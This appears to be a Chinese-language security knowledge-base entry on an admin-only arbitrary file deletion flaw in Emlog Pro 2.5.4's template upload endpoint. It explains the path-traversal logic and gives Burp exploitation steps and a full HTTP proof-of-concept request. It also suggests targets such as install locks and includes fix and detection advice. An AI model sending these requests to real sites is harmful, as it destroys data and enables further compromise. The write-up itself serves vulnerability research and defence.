---
id: web-generic-file-inclusion-emlogpro-tpl-upload-origin-image-unlink-delete
title: Emlog Pro tpl.php 旧图删除路径拼接：origin_image 经 str_replace(BLOG_URL) 后拼 ../../../../ 直连 unlink 任意文件删除
type: scenario
domain: web
path: web/generic/file-inclusion
technique: emlogpro-origin-image-url-traversal-unlink
tags:
- php
- emlog
- path-traversal
- file-delete
- unlink
- cms
- post-auth
cve: []
affected_versions: EmlogPro 2.5.4（原文明确标称最新版本存在该漏洞）
severity: medium
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-12'
verification:
  verified_by: V1078
  verified_at: '2026-12-12T14:02:43+08:00'
  notes: 已对照原文与5图核对：Emlog下载页明确标称最新版本Pro 2.5.4、tpl.php代码中User::isAdmin、origin_image需含uploadfile、str_replace(BLOG_URL)后拼../../../../再unlink、容器/app下file.txt经Burp请求origin_image=http://host/content/uploadfile/../../file.txt删除成功（图01-05）均一致；affected_versions按原文明确标称保留；属后台管理员post-auth任意文件删除，卡中已注明
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-emlogpro-tpl-upload-origin-image-unlink-delete/
draft: false
kb_aliases:
- Emlog Pro 任意文件删除
- tpl.php origin_image
- tpl_upload 删除旧图
- EmlogPro 2.5.4 漏洞
- 旧图 URL 路径穿越
---

## 一句话结论

Emlog Pro 2.5.4 的模板设置 AJAX 接口 `content/plugins/tpl_options/actions/tpl.php` 在 `action=tpl_upload` 时，把用户可控的 `origin_image`（旧图 URL）先 `str_replace(BLOG_URL, '')` 去掉站点前缀、再拼上 `../../../../` 后直接 `unlink`；由于只要求该值包含 `uploadfile` 子串，构造 `http://host/content/uploadfile/../../target.txt` 即可让最终路径落到站点根目录下的任意文件，管理员会话下实现任意文件删除。

## 原理

- 漏洞入口在模板设置的图片裁剪上传逻辑：上传新图成功后"删除旧图"，旧图地址来自请求参数 `origin_image`。
- 关键代码逻辑：
  - 前置检查 `if (!empty(trim($origin_image)) && strpos($origin_image, 'uploadfile') !== false)`——只要求旧图字符串里出现 `uploadfile`；
  - `$path = '../../../../' . str_replace(BLOG_URL, '', $origin_image);`
  - `if (file_exists($path)) { unlink($path); }`
- `str_replace(BLOG_URL, '', ...)` 只剥离站点基址，不校验剩余部分；`../../../../` 从 `content/plugins/tpl_options/actions/` 向上四层正好回到站点根（actions → tpl_options → plugins → content → 根）。
- 剩余部分取 `/content/uploadfile/../../file.txt`：其中 `/content/uploadfile/../..` 两级 `..` 恰好把 `content/uploadfile` 抵消回站点根，最终解析为站点根下的 `file.txt`。`uploadfile` 子串只是用来过前置检查，并不限定真实目录。
- 整个删除动作没有对最终路径做 `realpath` 边界校验、没有 `basename` 化，也没有白名单目录，所以只要相对路径能解析到目标文件，`file_exists` 为真就会执行 `unlink`。
- 权限层面：脚本开头有 `User::isAdmin()` 检查，因此这是**后台管理员**触发的任意文件删除（可删安装锁文件、配置、模板等），不是未授权漏洞；危害取决于删除目标对后续攻击链的支撑（如删安装锁后重装、删安全配置等）。

## 触发条件

- 目标为 Emlog Pro 2.5.4（原文标称受影响版本）；
- 攻击者持有管理员会话（`EM_AUTHCOOKIE_*` 或后台登录态）；
- PHP 进程对目标文件有删除权限；
- 目标文件路径可由"站点基址 + `/content/uploadfile/../../` + 相对路径"构造出来（站点根内文件均可）。

## 利用步骤

1. 以管理员登录后台，进入 外观 → 模板 → 默认模板 → 头部设置。
2. 选择任意图片上传（正常上传一张图即可），Burp 拦截请求。
3. 请求为 `POST /content/plugins/tpl_options/actions/tpl.php`，multipart 表单包含 `action=tpl_upload`、`image`（正常图片）与 `origin_image`。
4. 把 `origin_image` 改为 `http://<站点基址>/content/uploadfile/../../<目标相对路径>`（如 `../../file.txt`），保持包含 `uploadfile` 子串。
5. 放行请求；服务端上传新图后执行 `unlink`，目标文件被删除（原文在容器 `/app/file.txt` 验证成功）。
6. 可按需删除安装锁、`.user.ini`、模板文件等，但需自行评估后续利用链。

## PoC

```http
POST /content/plugins/tpl_options/actions/tpl.php HTTP/1.1
Host: target:8000
Cookie: PHPSESSID=<admin session>; EM_AUTHCOOKIE_xxx=<admin cookie>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="action"

tpl_upload
------X
Content-Disposition: form-data; name="image"; filename="logo.png"
Content-Type: image/png

<任意 PNG 字节>
------X
Content-Disposition: form-data; name="origin_image"

http://target:8000/content/uploadfile/../../file.txt
------X--
```

响应 `{"code":"success",...}` 后目标文件即被删除；原文实测删除 `/app/file.txt` 成功。

## 变体与关联

- 变体：其它 CMS/插件的"上传新图删除旧图"逻辑若同样用 URL 拼接 + `unlink`，可套用同一思路（满足子串检查后让 `..` 抵消固定目录）。
- 关联：同类 PHP 文件删除路径穿越见 [[web-generic-file-inclusion-baijiacms-file-delete-path-traversal-unlink]]、[[web-generic-file-inclusion-baijiacms-database-backup-delete-base64-rmdirs]]；Logo 删除类入口见 [[web-generic-file-inclusion-anythingllm-normalizepath-space-traversal]]。
- 边界：非管理员不可触发；目标文件需存在且进程有权限；若中间件/框架对 `..` 做归一化或 `open_basedir` 限制，删除会失败。

## 检测与防御

- 修复：删除旧图时不要信任 URL，用 `basename()` 或服务端记录的附件 ID/相对路径；对 `realpath($path)` 校验必须位于上传目录内；禁止 `..` 与协议/主机前缀。
- 加固：后台高危操作加二次确认与审计；`open_basedir` 限制 PHP 可访问目录；文件删除接口只允许删除本系统生成且登记过的附件。
- 检测：请求参数中出现 `uploadfile/../`、`../` 与站点基址拼接的异常值；监控 `unlink` 调用栈中路径包含 `..` 或指向站点根/配置目录的行为。
